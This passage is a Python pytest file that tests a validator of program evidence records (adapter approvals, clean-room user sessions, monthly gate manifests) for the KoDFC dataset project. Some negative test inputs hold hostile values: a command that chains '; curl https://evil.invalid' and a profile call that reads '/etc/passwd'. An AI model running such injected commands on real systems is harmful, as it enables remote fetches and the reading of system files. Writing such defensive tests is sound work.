from __future__ import annotations

import hashlib
import json
import os
import subprocess
from collections.abc import Iterator
from copy import deepcopy
from pathlib import Path
from typing import Any

import pytest
import yaml

import kodfc.program.program_evidence as evidence_module
import kodfc.secure_io as secure_io_module
from kodfc.program.program_evidence import (
    ADAPTER_APPROVAL_PATH,
    CANONICAL_GATE_COMMANDS,
    EXTERNAL_SESSION_PATH,
    MAX_EVIDENCE_FILE_BYTES,
    MONTHLY_GATE_PATH,
    REQUIRED_GATE_CHECK_IDS,
    validate_program_evidence,
)

PROJECT_ROOT = Path(__file__).resolve().parents[1]
FIXTURES = Path(__file__).parent / "fixtures"


def _write_jsonl(root: Path, relative_path: str, records: list[dict[str, Any]]) -> Path:
    target = root / relative_path
    target.parent.mkdir(parents=True, exist_ok=True)
    target.write_text(
        "".join(f"{json.dumps(record, ensure_ascii=False)}\n" for record in records),
        encoding="utf-8",
    )
    return target


def _prepare_adapter_artifacts(root: Path) -> tuple[str, str, str, str]:
    fixture_path = "tests/fixtures/provider/catalog.synthetic.csv"
    implementation_path = "src/kodfc/collectors/provider_adapter.py"
    fixture = root / fixture_path
    implementation = root / implementation_path
    fixture.parent.mkdir(parents=True)
    implementation.parent.mkdir(parents=True)
    fixture.write_text("id,name\nsynthetic-1,합성 데이터\n", encoding="utf-8")
    implementation.write_text("def normalize() -> None:\n    return None\n", encoding="utf-8")
    return (
        fixture_path,
        hashlib.sha256(fixture.read_bytes()).hexdigest(),
        implementation_path,
        hashlib.sha256(implementation.read_bytes()).hexdigest(),
    )


def _adapter_record(root: Path) -> dict[str, Any]:
    fixture_path, fixture_sha, implementation_path, implementation_sha = _prepare_adapter_artifacts(
        root
    )
    return {
        "$schema": "../../../schemas/adapter-approval-record.schema.json",
        "schema_version": "0.1.0",
        "adapter_id": "nia-provider-catalog",
        "provider": {"id": "nia", "name": "합성 제공처"},
        "official_source_url": "https://data.example.org/catalog",
        "snapshot": {"name": "synthetic-snapshot-20260731", "date": "2026-07-31"},
        "fixture": {"path": fixture_path, "sha256": fixture_sha},
        "implementation": {"path": implementation_path, "sha256": implementation_sha},
        "verified_at": "2026-08-01T09:00:00+09:00",
        "review": {
            "reviewer": "reviewer-alice",
            "owner": "owner-bob",
            "pull_request_url": "https://github.com/example/kodfc/pull/101",
        },
    }


def _session_record(
    root: Path,
    *,
    session_id: str = "external-session-001",
    participant_identity: str = "external-carol",
    artifact_variant: str = "",
) -> dict[str, Any]:
    tutorial = root / "docs" / "end-to-end-tutorial.md"
    fixture = root / "examples" / "end-to-end" / "catalog.synthetic.csv"
    tutorial.parent.mkdir(parents=True, exist_ok=True)
    fixture.parent.mkdir(parents=True, exist_ok=True)
    tutorial.write_text("# 클린룸 튜토리얼\n", encoding="utf-8")
    fixture.write_text("구축년도,데이터명\n2026,합성 예제\n", encoding="utf-8")
    dataset_id = "aihub-999999930"
    variant = f"-{artifact_variant}" if artifact_variant else ""
    collected_path = f"catalog/collected{variant}.jsonl"
    catalog_path = f"catalog/datasets{variant}.jsonl"
    profile_path = f"reports/profiles/{dataset_id}/profile{variant}.json"
    card_path = f"cards/aihub{variant}/{dataset_id}.yaml"

    catalog_entry = json.loads((FIXTURES / "catalog-valid.jsonl").read_text(encoding="utf-8"))
    catalog_entry["dataset_id"] = dataset_id
    catalog_entry["card_path"] = card_path
    catalog_entry["source"]["source_dataset_id"] = "SYNTHETIC-999999930"
    collected_entry = deepcopy(catalog_entry)
    collected_entry.pop("card_path")
    _write_jsonl(root, collected_path, [collected_entry])
    final_catalog = _write_jsonl(root, catalog_path, [catalog_entry])

    profile_document = json.loads(
        (FIXTURES / "profile-report-v0.1-legacy.json").read_text(encoding="utf-8")
    )
    profile_document["dataset_id"] = dataset_id
    profile_document["input_path"] = fixture.name
    profile_document["execution_environment"] = {
        "python_implementation": "CPython",
        "python_version": "3.12.4",
        "platform_system": "Linux",
        "platform_release": "6.8",
        "platform_machine": "x86_64",
    }
    profile_target = root / profile_path
    profile_target.parent.mkdir(parents=True, exist_ok=True)
    profile_target.write_text(
        json.dumps(profile_document, ensure_ascii=False, sort_keys=True),
        encoding="utf-8",
    )
    profile_sha256 = hashlib.sha256(profile_target.read_bytes()).hexdigest()

    card_document = yaml.safe_load((FIXTURES / "card-valid.yaml").read_text(encoding="utf-8"))
    card_document["card_id"] = dataset_id
    card_document["dataset_id"] = dataset_id
    card_document["review"]["status"] = "draft"
    card_document["review"]["level"] = "local_profile"
    card_document["review"]["reviewed_at"] = "2026-08-01"
    card_document["review"]["reviewers"] = [participant_identity]
    card_document["review"]["evidence"].append(
        {
            "id": "local-profile-report",
            "type": "local_profile",
            "description": "합성 clean-room profile report",
            "uri": profile_path,
            "sha256": profile_sha256,
        }
    )
    card_document["data_profile"]["scope"] = "local_sample"
    card_target = root / card_path
    card_target.parent.mkdir(parents=True, exist_ok=True)
    card_target.write_text(
        yaml.safe_dump(card_document, allow_unicode=True, sort_keys=False),
        encoding="utf-8",
    )

    return {
        "$schema": "../../../schemas/external-user-session.schema.json",
        "schema_version": "0.1.0",
        "session_id": session_id,
        "session_date": "2026-08-01",
        "commit_sha": "a" * 40,
        "participant": {
            "identity": participant_identity,
            "role": "ML engineer",
            "relationship": "external_to_maintainers",
        },
        "scenario": {
            "kind": "clean_room",
            "description": "빈 환경에서 설치와 조회 흐름을 검증",
            "tasks": ["wheel 설치", "카탈로그 조회"],
        },
        "workflow": {
            "tutorial": {
                "path": "docs/end-to-end-tutorial.md",
                "sha256": hashlib.sha256(tutorial.read_bytes()).hexdigest(),
            },
            "dataset_id": "aihub-999999930",
            "input": {
                "path": "examples/end-to-end/catalog.synthetic.csv",
                "sha256": hashlib.sha256(fixture.read_bytes()).hexdigest(),
                "classification": "synthetic_public_fixture",
            },
            "outputs": {
                "catalog": {
                    "path": catalog_path,
                    "sha256": hashlib.sha256(final_catalog.read_bytes()).hexdigest(),
                },
                "profile_report": {
                    "path": profile_path,
                    "sha256": profile_sha256,
                },
                "fitness_card": {
                    "path": card_path,
                    "sha256": hashlib.sha256(card_target.read_bytes()).hexdigest(),
                },
            },
        },
        "environment": {
            "operating_system": "Ubuntu 24.04",
            "architecture": "x86_64",
            "python_version": "3.12.4",
            "install_method": "새 가상환경에 wheel 설치",
            "clean_checkout": True,
        },
        "commands": [
            {
                "operation": "catalog_collect",
                "command": (
                    "kodfc catalog collect-nia-aihub input/catalog.synthetic.csv "
                    f"--collected-at 2026-08-01 --output {collected_path}"
                ),
                "status": "passed",
                "exit_code": 0,
                "summary": "합성 공식 형식 메타데이터 수집",
            },
            {
                "operation": "catalog_validate",
                "command": f"kodfc catalog validate {collected_path}",
                "status": "passed",
                "exit_code": 0,
                "summary": "수집 카탈로그 검증",
            },
            {
                "operation": "profile",
                "command": (
                    "kodfc profile catalog.synthetic.csv --allowed-root input "
                    f"--dataset-id {dataset_id} --output-format json --output {profile_path}"
                ),
                "status": "passed",
                "exit_code": 0,
                "summary": "비공개 기본값 profile 생성",
            },
            {
                "operation": "catalog_link_card",
                "command": (
                    f"kodfc catalog link-card {collected_path} --dataset-id {dataset_id} "
                    f"--card-path {card_path} --output {catalog_path}"
                ),
                "status": "passed",
                "exit_code": 0,
                "summary": "카탈로그에 카드 경로 연결",
            },
            {
                "operation": "card_init",
                "command": (
                    f"kodfc card init --repository-root . --dataset-id {dataset_id} "
                    f"--reviewer {participant_identity} --reviewed-at 2026-08-01 "
                    f"--profile-report {profile_path}"
                ),
                "status": "passed",
                "exit_code": 0,
                "summary": "profile을 연결한 카드 초안 생성",
            },
            {
                "operation": "card_validate",
                "command": f"kodfc card validate {card_path}",
                "status": "passed",
                "exit_code": 0,
                "summary": "연결 카드 검증",
            },
            {
                "operation": "repository_status",
                "command": "kodfc repository status --repository-root .",
                "status": "passed",
                "exit_code": 0,
                "summary": "저장소 교차 참조 검증",
            },
        ],
        "findings": [
            {
                "id": "finding-doc-001",
                "summary": "설치 설명 확인",
                "disposition": "resolved",
                "disposition_notes": "검토 PR에서 설명 보완",
                "evidence_url": "https://github.com/example/kodfc/issues/7",
            }
        ],
        "review": {
            "reviewer": "reviewer-alice",
            "owner": "owner-bob",
            "reviewed_at": "2026-08-01T18:00:00+09:00",
            "evidence_url": "https://github.com/example/kodfc/pull/102",
        },
    }


def _gate_record(month: str = "2026-08") -> dict[str, Any]:
    return {
        "$schema": "../../../schemas/monthly-gate-manifest.schema.json",
        "schema_version": "0.1.0",
        "month": month,
        "commit_sha": "b" * 40,
        "repository_state": "clean",
        "owners": {
            "catalog": "catalog-alice",
            "fitness_cards": "cards-bob",
            "local_profiles": "profiles-carol",
            "pytorch": "pytorch-dan",
            "mcp": "mcp-hana",
            "provider_adapters": "adapters-eun",
            "external_validation": "validation-frank",
            "release": "release-grace",
        },
        "commands": [
            {
                "check_id": check_id,
                "command": CANONICAL_GATE_COMMANDS[check_id],
                "status": "passed",
                "exit_code": 0,
                "summary": f"{check_id} 통과",
                "evidence_url": "https://github.com/pytorchkr/KoDFC/actions/runs/1",
            }
            for check_id in sorted(REQUIRED_GATE_CHECK_IDS[month])
        ],
        "evidence_urls": {
            "ci": "https://github.com/pytorchkr/KoDFC/actions/runs/1",
            "release": "https://github.com/pytorchkr/KoDFC/releases/tag/v0.1.0-rc1",
            "review": "https://github.com/pytorchkr/KoDFC/pull/103",
        },
        "accepted_counts": {
            "catalogs": 30,
            "fitness_cards": 5,
            "local_profiles": 0,
            "pytorch_examples": 0,
            "official_provider_adapters": 1,
            "external_user_sessions": 1,
        },
        "omissions": [],
        "follow_ups": [
            {
                "owner_role": "local_profiles",
                "action": "승인된 로컬 데이터로 프로파일 증거 생성",
                "due_date": "2026-08-31",
            }
        ],
    }


def test_july_canonical_commands_are_shell_valid_and_present_in_ci() -> None:
    workflow = (PROJECT_ROOT / ".github" / "workflows" / "ci.yml").read_text(encoding="utf-8")

    for check_id in sorted(REQUIRED_GATE_CHECK_IDS["2026-07"]):
        command = CANONICAL_GATE_COMMANDS[check_id]
        syntax = subprocess.run(
            ["bash", "-n", "-c", command],
            check=False,
            capture_output=True,
            text=True,
        )
        assert syntax.returncode == 0, f"{check_id}: {syntax.stderr}"
        assert command in workflow, check_id

    assert "fresh_wheel_profile_smoke" in REQUIRED_GATE_CHECK_IDS["2026-07"]
    assert "fetch-depth: 0" in workflow
    assert "evidence readiness --repository-root . --month 2026-07" in workflow


@pytest.fixture
def complete_evidence_root(tmp_path: Path) -> Iterator[Path]:
    adapter = _adapter_record(tmp_path)
    session = _session_record(tmp_path)
    july = _gate_record("2026-07")
    july["accepted_counts"]["catalogs"] = 3
    july["accepted_counts"]["fitness_cards"] = 2
    august = _gate_record("2026-08")
    _write_jsonl(tmp_path, ADAPTER_APPROVAL_PATH, [adapter])
    _write_jsonl(tmp_path, EXTERNAL_SESSION_PATH, [session])
    _write_jsonl(tmp_path, MONTHLY_GATE_PATH, [august, july])
    yield tmp_path


def test_missing_fixed_evidence_files_are_valid_zero_counts(tmp_path: Path) -> None:
    report = validate_program_evidence(tmp_path)

    assert report.is_valid
    assert report.latest_gate_month is None
    assert report.as_dict()["accepted_counts"] == {
        "official_provider_adapters": 0,
        "external_user_sessions": 0,
        "monthly_gates": 0,
        "published_releases": 0,
    }
    assert not report.release_publications.is_ready


def test_complete_records_validate_artifact_hashes_and_counts(
    complete_evidence_root: Path,
) -> None:
    report = validate_program_evidence(complete_evidence_root)

    assert report.is_valid
    assert report.latest_gate_month == "2026-08"
    assert report.adapter_approvals.accepted_count == 1
    assert report.external_user_sessions.accepted_count == 1
    assert report.monthly_gates.accepted_count == 2
    assert report.latest_gate_accepted_counts is not None
    assert report.latest_gate_accepted_counts["catalogs"] == 30


def test_adapter_and_session_id_changes_do_not_duplicate_semantic_evidence(
    tmp_path: Path,
) -> None:
    adapter = _adapter_record(tmp_path)
    adapter_clone = deepcopy(adapter)
    adapter_clone["adapter_id"] = "nia-provider-catalog-copy"
    session = _session_record(tmp_path)
    session_clone = deepcopy(session)
    session_clone["session_id"] = "external-session-002"
    session_clone["participant"]["identity"] = "EXTERNAL-CAROL"
    _write_jsonl(tmp_path, ADAPTER_APPROVAL_PATH, [adapter, adapter_clone])
    _write_jsonl(tmp_path, EXTERNAL_SESSION_PATH, [session, session_clone])

    report = validate_program_evidence(tmp_path)

    assert not report.is_valid
    assert report.adapter_approvals.accepted_count == 0
    assert report.external_user_sessions.accepted_count == 0
    assert any("ID 변경" in issue.message for issue in report.adapter_approvals.issues)
    assert any("ID 변경" in issue.message for issue in report.external_user_sessions.issues)


def test_distinct_adapter_and_session_evidence_records_are_accepted(tmp_path: Path) -> None:
    adapter = _adapter_record(tmp_path)
    distinct_adapter = deepcopy(adapter)
    distinct_adapter["adapter_id"] = "second-provider-catalog"
    distinct_adapter["provider"] = {"id": "kdata", "name": "두 번째 합성 제공처"}
    distinct_adapter["official_source_url"] = "https://data.example.org/second-catalog"
    session = _session_record(tmp_path)
    distinct_session = _session_record(
        tmp_path,
        session_id="external-session-002",
        participant_identity="external-david",
        artifact_variant="session-2",
    )
    _write_jsonl(tmp_path, ADAPTER_APPROVAL_PATH, [adapter, distinct_adapter])
    _write_jsonl(tmp_path, EXTERNAL_SESSION_PATH, [session, distinct_session])

    report = validate_program_evidence(tmp_path)

    assert report.is_valid
    assert report.adapter_approvals.accepted_count == 2
    assert report.external_user_sessions.accepted_count == 2


@pytest.mark.parametrize(
    "field",
    [
        "catalogs",
        "fitness_cards",
        "local_profiles",
        "pytorch_examples",
        "official_provider_adapters",
        "external_user_sessions",
        "large_profiles",
    ],
)
def test_monthly_gate_cumulative_counts_cannot_decrease(tmp_path: Path, field: str) -> None:
    july = _gate_record("2026-07")
    august = _gate_record("2026-08")
    july["accepted_counts"][field] = 2
    august["accepted_counts"][field] = 1
    _write_jsonl(tmp_path, MONTHLY_GATE_PATH, [august, july])

    report = validate_program_evidence(tmp_path)

    assert not report.is_valid
    assert any(
        field in issue.location and "감소" in issue.message for issue in report.monthly_gates.issues
    )


def test_latest_gate_cannot_claim_missing_adapter_or_session_records(tmp_path: Path) -> None:
    _write_jsonl(tmp_path, MONTHLY_GATE_PATH, [_gate_record()])

    report = validate_program_evidence(tmp_path)

    assert not report.is_valid
    assert len(report.cross_file_issues) == 2
    assert report.adapter_approvals.accepted_count == 0
    assert report.external_user_sessions.accepted_count == 0


def test_monthly_gate_exposes_audit_digest_and_accepted_id_snapshot(tmp_path: Path) -> None:
    gate = _gate_record()
    gate["repository_audit_sha256"] = f"sha256:{'c' * 64}"
    gate["accepted_counts"] = {
        **gate["accepted_counts"],
        "catalogs": 0,
        "fitness_cards": 0,
        "official_provider_adapters": 0,
        "external_user_sessions": 0,
        "large_profiles": 0,
    }
    gate["accepted_ids"] = {
        "catalogs": [],
        "fitness_cards": [],
        "local_profiles": [],
        "pytorch_examples": [],
        "official_provider_adapters": [],
        "external_user_sessions": [],
        "large_profiles": [],
    }
    _write_jsonl(tmp_path, MONTHLY_GATE_PATH, [gate])

    report = validate_program_evidence(tmp_path)

    assert report.is_valid
    assert report.latest_gate_commit_sha == "b" * 40
    assert report.latest_gate_repository_audit_sha256 == f"sha256:{'c' * 64}"
    assert report.latest_gate_accepted_ids == {
        "catalogs": (),
        "external_user_sessions": (),
        "fitness_cards": (),
        "large_profiles": (),
        "local_profiles": (),
        "official_provider_adapters": (),
        "pytorch_examples": (),
    }


def test_monthly_gate_rejects_count_and_accepted_id_mismatch(tmp_path: Path) -> None:
    gate = _gate_record()
    gate["accepted_counts"]["official_provider_adapters"] = 0
    gate["accepted_counts"]["external_user_sessions"] = 0
    gate["accepted_ids"] = {
        "catalogs": ["not-supported-catalog"],
        "fitness_cards": [],
        "local_profiles": [],
        "pytorch_examples": [],
        "official_provider_adapters": [],
        "external_user_sessions": [],
        "large_profiles": [],
    }
    _write_jsonl(tmp_path, MONTHLY_GATE_PATH, [gate])

    report = validate_program_evidence(tmp_path)

    assert not report.is_valid
    assert any("accepted_ids 1건" in issue.message for issue in report.monthly_gates.issues)


def test_any_invalid_gate_hides_latest_gate_and_skips_cross_file_claims(tmp_path: Path) -> None:
    valid_gate = _gate_record("2026-08")
    invalid_gate = _gate_record("2026-09")
    invalid_gate["commands"][0]["exit_code"] = 7
    _write_jsonl(tmp_path, MONTHLY_GATE_PATH, [valid_gate, invalid_gate])

    report = validate_program_evidence(tmp_path)

    assert not report.is_valid
    assert report.monthly_gates.record_count == 1
    assert report.monthly_gates.accepted_count == 0
    assert report.latest_gate_month is None
    assert report.latest_gate_accepted_counts is None
    assert report.cross_file_issues == ()


def test_adapter_hash_mismatch_and_authenticated_urls_are_rejected(tmp_path: Path) -> None:
    record = _adapter_record(tmp_path)
    record["fixture"]["sha256"] = "0" * 64
    record["official_source_url"] = "https://data.example.org/catalog?serviceKey=SECRET"
    _write_jsonl(tmp_path, ADAPTER_APPROVAL_PATH, [record])

    report = validate_program_evidence(tmp_path)

    assert not report.is_valid
    messages = " ".join(issue.message for issue in report.adapter_approvals.issues)
    assert "SHA-256" in messages
    assert "인증정보" in messages
    assert "SECRET" not in json.dumps(report.as_dict(), ensure_ascii=False)


def test_adapter_review_reference_must_be_a_pull_request(tmp_path: Path) -> None:
    record = _adapter_record(tmp_path)
    record["review"]["pull_request_url"] = "https://github.com/example/kodfc/issues/101"
    _write_jsonl(tmp_path, ADAPTER_APPROVAL_PATH, [record])

    report = validate_program_evidence(tmp_path)

    assert not report.is_valid
    assert "pull request" in report.adapter_approvals.issues[0].message


def test_adapter_artifact_symlink_and_ai_reviewer_are_rejected(tmp_path: Path) -> None:
    record = _adapter_record(tmp_path)
    fixture = tmp_path / record["fixture"]["path"]
    outside = tmp_path / "outside.synthetic.csv"
    outside.write_text("restricted-content", encoding="utf-8")
    fixture.unlink()
    fixture.symlink_to(outside)
    record["review"]["reviewer"] = "ChatGPT"
    _write_jsonl(tmp_path, ADAPTER_APPROVAL_PATH, [record])

    report = validate_program_evidence(tmp_path)

    assert not report.is_valid
    messages = " ".join(issue.message for issue in report.adapter_approvals.issues)
    assert "안전하게 읽을 수 없습니다" in messages
    assert "자동화" in messages


def test_automated_people_and_maintainer_participant_are_rejected(tmp_path: Path) -> None:
    session = _session_record(tmp_path)
    session["participant"]["identity"] = "reviewer-alice"
    session["participant"]["role"] = "project maintainer"
    session["review"]["owner"] = "release-bot"
    _write_jsonl(tmp_path, EXTERNAL_SESSION_PATH, [session])
    gate = _gate_record()
    gate["owners"]["release"] = "github-actions[bot]"
    gate["accepted_counts"]["official_provider_adapters"] = 0
    gate["accepted_counts"]["external_user_sessions"] = 0
    _write_jsonl(tmp_path, MONTHLY_GATE_PATH, [gate])

    report = validate_program_evidence(tmp_path)

    assert not report.is_valid
    messages = " ".join(
        issue.message
        for file_report in (report.external_user_sessions, report.monthly_gates)
        for issue in file_report.issues
    )
    assert "다른 사람" in messages
    assert "maintainer" in messages
    assert "자동화" in messages


def test_external_session_requires_complete_cleanroom_workflow(tmp_path: Path) -> None:
    session = _session_record(tmp_path)
    session["workflow"]["tutorial"]["sha256"] = "e" * 64
    session["workflow"]["outputs"]["profile_report"]["path"] = "outside/profile.json"
    _write_jsonl(tmp_path, EXTERNAL_SESSION_PATH, [session])

    report = validate_program_evidence(tmp_path)

    assert not report.is_valid
    messages = " ".join(issue.message for issue in report.external_user_sessions.issues)
    assert "SHA-256" in messages
    assert "profile_report" in messages


def test_external_session_requires_all_seven_operations(tmp_path: Path) -> None:
    session = _session_record(tmp_path)
    session["commands"].pop(2)
    _write_jsonl(tmp_path, EXTERNAL_SESSION_PATH, [session])

    report = validate_program_evidence(tmp_path)

    assert not report.is_valid
    assert any("minItems" in issue.message for issue in report.external_user_sessions.issues)


@pytest.mark.parametrize(
    "unsafe_command",
    [
        "kodfc profile input.csv --dataset-id aihub-999999930; curl https://evil.invalid",
        "kodfc profile ../outside.csv --dataset-id aihub-999999930",
        "uv run kodfc profile input.csv --dataset-id aihub-999999930",
    ],
)
def test_external_session_rejects_unscoped_or_shell_commands(
    tmp_path: Path,
    unsafe_command: str,
) -> None:
    session = _session_record(tmp_path)
    session["commands"][2]["command"] = unsafe_command
    _write_jsonl(tmp_path, EXTERNAL_SESSION_PATH, [session])

    report = validate_program_evidence(tmp_path)

    assert not report.is_valid
    assert any(
        "허용된 kodfc CLI 문법" in issue.message for issue in report.external_user_sessions.issues
    )


@pytest.mark.parametrize(
    "mutated_command",
    [
        (
            "kodfc profile catalog.synthetic.csv --allowed-root input "
            "--dataset-id aihub-999999930 --output-format json "
            "--output reports/profiles/aihub-999999930/profile.json --help"
        ),
        (
            "kodfc profile catalog.synthetic.csv --allowed-root input "
            "--dataset-id aihub-999999930 --output-format json "
            "--output reports/profiles/aihub-999999930/profile.json --unknown value"
        ),
        (
            "kodfc profile catalog.synthetic.csv --allowed-root input "
            "--dataset-id aihub-999999930 --dataset-id aihub-999999930 "
            "--output-format json --output reports/profiles/aihub-999999930/profile.json"
        ),
        (
            "kodfc profile catalog.synthetic.csv --allowed-root input "
            "--dataset-id aihub-999999930 --output-format json --output"
        ),
        (
            "kodfc profile /etc/passwd --allowed-root / --dataset-id aihub-999999930 "
            "--output-format json --output reports/profiles/aihub-999999930/profile.json"
        ),
        (
            "kodfc profile catalog.synthetic.csv --allowed-root input "
            "--dataset-id aihub-999999930 --output-format json "
            "--output reports/profiles/aihub-999999930/profile.json --label-column -h"
        ),
        (
            "kodfc profile catalog.synthetic.csv --allowed-root input "
            "--dataset-id aihub-999999930 --output-format json "
            "--output reports/profiles/aihub-999999930/profile.json --seed --help"
        ),
    ],
)
def test_external_session_rejects_help_unknown_duplicate_missing_and_absolute_arguments(
    tmp_path: Path,
    mutated_command: str,
) -> None:
    session = _session_record(tmp_path)
    session["commands"][2]["command"] = mutated_command
    _write_jsonl(tmp_path, EXTERNAL_SESSION_PATH, [session])

    report = validate_program_evidence(tmp_path)

    assert not report.is_valid
    assert report.external_user_sessions.accepted_count == 0


def test_cleanroom_command_parser_allows_only_a_negative_integer_as_dash_prefixed_value() -> None:
    command = (
        "kodfc profile catalog.synthetic.csv --allowed-root input "
        "--dataset-id aihub-999999930 --output-format json "
        "--output reports/profiles/aihub-999999930/profile.json --seed -17"
    )

    parsed, error = evidence_module._parse_cleanroom_command("profile", command)

    assert error is None
    assert parsed is not None
    assert parsed.options["--seed"] == "-17"


@pytest.mark.parametrize(
    ("operation_index", "help_only_command"),
    [
        (0, "kodfc catalog collect-nia-aihub --help"),
        (1, "kodfc catalog validate --help"),
        (2, "kodfc profile --help"),
        (3, "kodfc catalog link-card --help"),
        (4, "kodfc card init --help"),
        (5, "kodfc card validate --help"),
        (6, "kodfc repository status --help"),
    ],
)
def test_external_session_rejects_help_only_command_for_every_operation(
    tmp_path: Path,
    operation_index: int,
    help_only_command: str,
) -> None:
    session = _session_record(tmp_path)
    session["commands"][operation_index]["command"] = help_only_command
    _write_jsonl(tmp_path, EXTERNAL_SESSION_PATH, [session])

    report = validate_program_evidence(tmp_path)

    assert not report.is_valid
    assert report.external_user_sessions.accepted_count == 0


@pytest.mark.parametrize(
    ("operation_index", "replacement"),
    [
        (
            0,
            "kodfc catalog collect-nia-aihub input/other.synthetic.csv "
            "--collected-at 2026-08-01 --output catalog/collected.jsonl",
        ),
        (1, "kodfc catalog validate catalog/other.jsonl"),
        (
            2,
            "kodfc profile catalog.synthetic.csv --allowed-root other "
            "--dataset-id aihub-999999930 --output-format json "
            "--output reports/profiles/aihub-999999930/profile.json",
        ),
        (
            3,
            "kodfc catalog link-card catalog/collected.jsonl "
            "--dataset-id aihub-999999930 --card-path cards/aihub/other.yaml "
            "--output catalog/datasets.jsonl",
        ),
        (
            4,
            "kodfc card init --repository-root . --dataset-id aihub-999999930 "
            "--reviewer someone-else --reviewed-at 2026-08-01 "
            "--profile-report reports/profiles/aihub-999999930/profile.json",
        ),
        (5, "kodfc card validate cards/aihub/other.yaml"),
        (6, "kodfc repository status --repository-root cleanroom"),
    ],
)
def test_external_session_links_every_command_argument_to_workflow(
    tmp_path: Path,
    operation_index: int,
    replacement: str,
) -> None:
    session = _session_record(tmp_path)
    session["commands"][operation_index]["command"] = replacement
    _write_jsonl(tmp_path, EXTERNAL_SESSION_PATH, [session])

    report = validate_program_evidence(tmp_path)

    assert not report.is_valid
    assert any("workflow" in issue.message for issue in report.external_user_sessions.issues)


@pytest.mark.parametrize("artifact_name", ["catalog", "profile_report", "fitness_card"])
def test_external_session_requires_real_single_link_output_with_matching_digest(
    tmp_path: Path,
    artifact_name: str,
) -> None:
    session = _session_record(tmp_path)
    artifact = session["workflow"]["outputs"][artifact_name]
    target = tmp_path / artifact["path"]
    target.unlink()
    artifact["sha256"] = "e" * 64
    _write_jsonl(tmp_path, EXTERNAL_SESSION_PATH, [session])

    report = validate_program_evidence(tmp_path)

    assert not report.is_valid
    assert report.external_user_sessions.accepted_count == 0
    assert any("artifact" in issue.message for issue in report.external_user_sessions.issues)


def test_external_session_rejects_hardlinked_output(tmp_path: Path) -> None:
    session = _session_record(tmp_path)
    artifact = session["workflow"]["outputs"]["profile_report"]
    target = tmp_path / artifact["path"]
    second_link = target.with_name("profile-copy.json")
    os.link(target, second_link)
    _write_jsonl(tmp_path, EXTERNAL_SESSION_PATH, [session])

    report = validate_program_evidence(tmp_path)

    assert not report.is_valid
    assert report.external_user_sessions.accepted_count == 0


def test_external_session_rejects_structurally_unrelated_output_even_with_current_digest(
    tmp_path: Path,
) -> None:
    session = _session_record(tmp_path)
    artifact = session["workflow"]["outputs"]["catalog"]
    target = tmp_path / artifact["path"]
    entry = json.loads(target.read_text(encoding="utf-8"))
    entry["dataset_id"] = "unrelated-synthetic-dataset"
    entry["card_path"] = "cards/aihub/unrelated-synthetic-dataset.yaml"
    target.write_text(json.dumps(entry, ensure_ascii=False) + "\n", encoding="utf-8")
    artifact["sha256"] = hashlib.sha256(target.read_bytes()).hexdigest()
    _write_jsonl(tmp_path, EXTERNAL_SESSION_PATH, [session])

    report = validate_program_evidence(tmp_path)

    assert not report.is_valid
    assert any("dataset_id" in issue.message for issue in report.external_user_sessions.issues)


def test_external_session_review_evidence_must_be_public_pull_request(tmp_path: Path) -> None:
    session = _session_record(tmp_path)
    session["review"]["evidence_url"] = "https://github.com/example/kodfc/issues/102"
    _write_jsonl(tmp_path, EXTERNAL_SESSION_PATH, [session])

    report = validate_program_evidence(tmp_path)

    assert not report.is_valid
    assert any("pull request" in issue.message for issue in report.external_user_sessions.issues)


def test_gate_missing_url_or_not_run_command_requires_omission_and_follow_up(
    tmp_path: Path,
) -> None:
    gate = _gate_record()
    gate["evidence_urls"]["release"] = None
    gate["commands"][0]["status"] = "not_run"
    gate["commands"][0]["exit_code"] = None
    gate["omissions"] = []
    gate["follow_ups"] = []
    gate["accepted_counts"]["official_provider_adapters"] = 0
    gate["accepted_counts"]["external_user_sessions"] = 0
    _write_jsonl(tmp_path, MONTHLY_GATE_PATH, [gate])

    report = validate_program_evidence(tmp_path)

    assert not report.is_valid
    assert any("omission" in issue.message for issue in report.monthly_gates.issues)


def test_monthly_gate_requires_human_mcp_owner(tmp_path: Path) -> None:
    missing = _gate_record()
    del missing["owners"]["mcp"]
    _write_jsonl(tmp_path, MONTHLY_GATE_PATH, [missing])

    report = validate_program_evidence(tmp_path)

    assert not report.is_valid
    assert any("owners" in issue.location for issue in report.monthly_gates.issues)

    automated = _gate_record()
    automated["owners"]["mcp"] = "mcp-bot"
    _write_jsonl(tmp_path, MONTHLY_GATE_PATH, [automated])
    report = validate_program_evidence(tmp_path)
    assert not report.is_valid
    assert "자동화" in " ".join(issue.message for issue in report.monthly_gates.issues)


def test_monthly_gate_accepts_mcp_follow_up_role(tmp_path: Path) -> None:
    gate = _gate_record()
    gate["follow_ups"].append(
        {
            "owner_role": "mcp",
            "action": "설치본 stdio 회귀를 독립 환경에서 재확인",
            "due_date": "2026-08-31",
        }
    )
    _write_jsonl(tmp_path, MONTHLY_GATE_PATH, [gate])

    report = validate_program_evidence(tmp_path)

    assert report.monthly_gates.is_valid


def test_monthly_gate_rejects_duplicate_or_relabeled_canonical_command(
    tmp_path: Path,
) -> None:
    gate = _gate_record()
    gate["commands"][0]["command"] = "uv run pytest"
    gate["commands"].append(deepcopy(gate["commands"][0]))
    _write_jsonl(tmp_path, MONTHLY_GATE_PATH, [gate])

    report = validate_program_evidence(tmp_path)

    assert not report.is_valid
    messages = " ".join(issue.message for issue in report.monthly_gates.issues)
    assert "canonical command" in messages
    assert "중복" in messages


def test_failed_required_gate_check_remains_visible_but_not_passed(tmp_path: Path) -> None:
    gate = _gate_record()
    gate["commands"][0]["status"] = "failed"
    gate["commands"][0]["exit_code"] = 1
    gate["omissions"] = [{"area": "required gate", "reason": "검증 실패"}]
    _write_jsonl(tmp_path, MONTHLY_GATE_PATH, [gate])

    report = validate_program_evidence(tmp_path)

    assert report.monthly_gates.is_valid
    snapshot = report.gate_snapshots[0]
    assert not snapshot.all_commands_passed
    assert gate["commands"][0]["check_id"] not in snapshot.passed_check_ids


def test_duplicate_key_and_deep_document_are_rejected(tmp_path: Path) -> None:
    adapter_path = tmp_path / ADAPTER_APPROVAL_PATH
    adapter_path.parent.mkdir(parents=True)
    adapter_path.write_text(
        '{"schema_version":"0.1.0","schema_version":"0.1.0"}\n',
        encoding="utf-8",
    )
    nested: object = "leaf"
    for _ in range(40):
        nested = {"nested": nested}
    _write_jsonl(tmp_path, EXTERNAL_SESSION_PATH, [nested])  # type: ignore[list-item]

    report = validate_program_evidence(tmp_path)

    assert not report.is_valid
    assert "중복 JSON 키" in report.adapter_approvals.issues[0].message
    assert "중첩 깊이" in report.external_user_sessions.issues[0].message


def test_invalid_utf8_is_reported_without_crashing(tmp_path: Path) -> None:
